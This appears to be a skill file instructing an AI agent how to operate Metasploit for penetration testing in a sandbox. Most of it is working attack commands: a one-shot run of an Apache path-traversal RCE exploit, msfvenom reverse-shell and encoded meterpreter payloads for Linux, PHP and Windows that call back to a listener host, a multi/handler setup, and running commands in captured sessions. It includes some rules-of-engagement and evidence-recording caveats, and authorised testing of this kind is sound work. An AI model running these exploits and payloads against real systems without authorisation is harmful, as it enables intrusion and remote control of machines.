---
name: metasploit
description: "Invoke skill to drive the baked metasploit-framework bundle: search modules by CVE/product, inspect a module's options and preconditions, run it one-shot with msfconsole -x, and generate payloads with msfvenom. Covers the read-only-sandbox constraints (HOME=/tmp, no interactive console, no msfdb) and the handler pattern for reverse shells."
---

# metasploit: module search, one-shot runs, payload generation

`msfconsole` and `msfvenom` are baked at `/opt/metasploit-framework` (6.5.14, omnibus bundle with its own ruby). The worker rootfs is read-only and there is no interactive shell tool, so **every invocation is one-shot** via `Bash` with `-x`.

## Boundaries

- `msfdb` is not running. No database, no `db_nmap`, no workspace. Use `nmap` directly and feed results by hand.
- The config root must be writable: **always prefix `HOME=/tmp`**. Without it msfconsole tries `/home/exec/.msf4` on the read-only rootfs and fails.
- `msfconsole` startup is ~10-20 s. Budget for it; do not retry in a tight loop.
- A module that "runs" is not a finding. The session, the response, or the file written is.
- Modules that write to the target (upload, exploit with payload) need the rules of engagement checked first.

## Phase 1: search

```bash
HOME=/tmp msfconsole -q -x "search cve:2021-44228; exit"
HOME=/tmp msfconsole -q -x "search type:exploit platform:linux name:apache; exit"
HOME=/tmp msfconsole -q -x "search type:auxiliary name:smb; exit"
```

`search` accepts `cve:`, `name:`, `platform:`, `type:`, `author:`, `osvdb:`. Rank column matters: `excellent` > `great` > `good` > `normal` > `average` > `low` > `manual`. Prefer `excellent`/`great`; a `manual` module needs hand-holding.

## Phase 2: inspect before running

```bash
HOME=/tmp msfconsole -q -x "info exploit/linux/http/apache_normalize_path_rce; exit"
```

Read `Available options`, `Required`, the description's version range, and `Payload information`. Check every required option against what you actually observed. If the version is outside the stated range, say so and stop.

## Phase 3: run one-shot

```bash
HOME=/tmp msfconsole -q -x "
  use exploit/linux/http/apache_normalize_path_rce;
  set RHOSTS 10.0.0.5;
  set RPORT 443;
  set SSL true;
  set TARGETURI /;
  set LHOST 203.0.113.9;
  set LPORT 4444;
  set ExitOnSession false;
  run -j;
  sleep 25;
  sessions -l;
  exit
"
```

- `run -j` backgrounds the job so the same `-x` script can list sessions.
- `sleep N` before `sessions -l` — the exploit needs time; 20-30 s is normal.
- `set ExitOnSession false` keeps the console alive for the session listing.
- `sessions -i <id> -c "id; hostname"` runs commands in a session without an interactive console.
- `sessions -k` kills; do it before the run ends or the session dies with the container.

## Phase 4: payloads with msfvenom

```bash
# list
msfvenom -l formats
msfvenom -l payloads | grep linux/x64
msfvenom -l encoders

# ELF reverse shell
msfvenom -p linux/x64/shell_reverse_tcp LHOST=203.0.113.9 LPORT=443 -f elf -o /tmp/x.elf

# staged, with encoding
msfvenom -p linux/x64/meterpreter/reverse_tcp LHOST=203.0.113.9 LPORT=443 \
  -e x64/xor_dynamic -i 3 -f elf -o /tmp/m.elf

# web payloads
msfvenom -p php/reverse_php LHOST=203.0.113.9 LPORT=443 -f raw -o /tmp/s.php
msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=203.0.113.9 LPORT=443 -f exe -o /tmp/s.exe
```

Write to `/tmp` (writable, `noexec` — run ELFs via `chmod +x` is not enough, use `/tmp` only for transfer; execute from `/workspace` if it must run locally).

## Phase 5: catch the shell

No `multi/handler` in a separate console. Either:

- let the module's own payload handler catch it (default), or
- for a payload dropped elsewhere, run the handler in the same one-shot script:

```bash
HOME=/tmp msfconsole -q -x "
  use exploit/multi/handler;
  set PAYLOAD linux/x64/shell_reverse_tcp;
  set LHOST 203.0.113.9;
  set LPORT 443;
  set ExitOnSession false;
  run -j;
  sleep 60;
  sessions -l;
  exit
"
```

The handler dies when the `-x` script exits. For a long-lived shell, keep the sleep long enough or re-run the handler.

## Phase 6: record

`record_fact` with: module path, every option set, the raw console output, session id, and what the session proved (`id`, `hostname`, file read). A module that failed is a fact too — record the error line.

## Tools

`msfconsole`, `msfvenom` (both baked), `nmap` for the fingerprint that drives the search, `searchsploit` for the EDB-ID behind a module.

## Completion self-check

- [ ] Module path and rank named; `info` read; version range checked against the real banner.
- [ ] Every required option set from observed values, not guesses.
- [ ] Raw console output in the task directory.
- [ ] Session proven with a command, or the failure line quoted.
- [ ] Session killed, or its lifetime stated.

---

## Worker checklist (every run)

- Restate intent in one line and do only that; no opportunistic detours.
- One module per hypothesis; write raw output into the task directory before summarising it.
- Record each candidate fact with evidence: module, options, output, session id, captured file.
- Stop on first environmental failure (missing tool, blocked egress, TLS/proxy) and hand off one copy-pastable command.
- Respect pacing: 2 req/s per host, one request in flight, unless the module needs more.
- Before finishing: list what was tested, what was skipped, and why.
- Never claim a result you did not observe; quote the raw line.

## Penetration testing checklist

- Always prefix `HOME=/tmp`; the rootfs is read-only.
- Fingerprint first, then `search cve:` / `name:` — never search blind.
- Prefer `excellent`/`great` rank; treat `manual` as a last resort.
- `info` the module and check the version range and every precondition.
- Set all required options from observed values; `show options` to confirm.
- `run -j` + `sleep` + `sessions -l` in one `-x` script; no interactive console exists.
- Prove the session with a command; quote the failure line when it does not open.
- Kill the session or state its lifetime.
- Record the EDB-ID when the module maps to one.
- Never report "exploitable" from a module hit alone.
